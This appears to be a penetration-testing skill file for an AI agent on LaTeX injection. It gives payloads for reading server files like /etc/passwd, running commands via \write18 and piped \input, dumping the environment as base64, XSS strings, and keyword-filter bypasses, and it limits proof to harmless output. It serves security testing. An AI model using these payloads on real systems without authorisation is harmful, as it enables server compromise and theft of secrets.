---
name: latex-injection
description: "LaTeX injection testing. Use when user input is compiled by a LaTeX/TeX engine (server-side PDF generation, math rendering) — aim for file read and RCE."
metadata:
  user-invocable: "true"
---

# LaTeX Injection

## Shortcut
If your input is compiled into a PDF/document, test file read with `\input{/etc/passwd}` or `\lstinputlisting{/etc/passwd}`. For RCE, try `\immediate\write18{id}` (needs `--shell-escape`) or `\input{|"id"}`. If `\usepackage` is blocked (past the preamble), use `\catcode` tricks or `^^`-hex to smuggle commands.

## Detection
- Submit `\input{/etc/hostname}` or `\verbatiminput{/etc/passwd}`; check if file content appears in the output PDF.
- Submit `\immediate\write18{id}\input{output}` — if `uid=` appears, shell-escape is on (RCE).

## Payloads
File read:
```tex
\input{/etc/passwd}
\lstinputlisting{/etc/passwd}
\usepackage{verbatim}\verbatiminput{/etc/passwd}    % raw, no interpretation
\newread\f \openin\f=/etc/issue \read\f to\l \text{\l} \closein\f
```
Command execution (needs `--shell-escape`):
```tex
\immediate\write18{id > output}\input{output}
\immediate\write18{env | base64 > o.tex}\input{o.tex}   % avoid bad chars
\input|ls|base64
\input{|"/bin/hostname"}
```
XSS (LaTeX->HTML / MathJax):
```tex
\url{javascript:alert(1)}   \href{javascript:alert(1)}{x}
\unicode{<img src=1 onerror=alert(1)>}
```

## Bypasses
- Past preamble (`\usepackage` unavailable): deactivate special chars then input scripts:
```tex
\catcode`\$=12 \catcode`\#=12 \catcode`\_=12 \catcode`\&=12 \input{script.pl}
```
- Blacklisted keyword: `^^`-hex a char, e.g. `\lstin^^70utlisting{/etc/passwd}` (`^^70`=`p`).

## Escalation & Impact
- `\write18` -> commands on the rendering server. File read -> source and secrets of the project.

## Proof
- The content of `/etc/hostname` or the line of `id` in the PDF. Nothing more: no reverse shell, no secrets.

## Do not report
- Your text shown as it is, not compiled. MathJax or KaTeX in the browser: nothing is read on the server there, only the xss question is left.
- `\write18` that does nothing. A default TeX Live allows a few listed programs only. Test file reading apart from it.
- A failed `/etc/passwd` doesn't show that the app is safe: TeX can refuse absolute paths. Try a file of the project, such as `\input{main}`.

## Tools
- [SSTImap](https://github.com/vladko312/SSTImap) can help detect; otherwise manual Repeater.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/LaTeX%20Injection
- https://0day.work/hacking-with-latex/
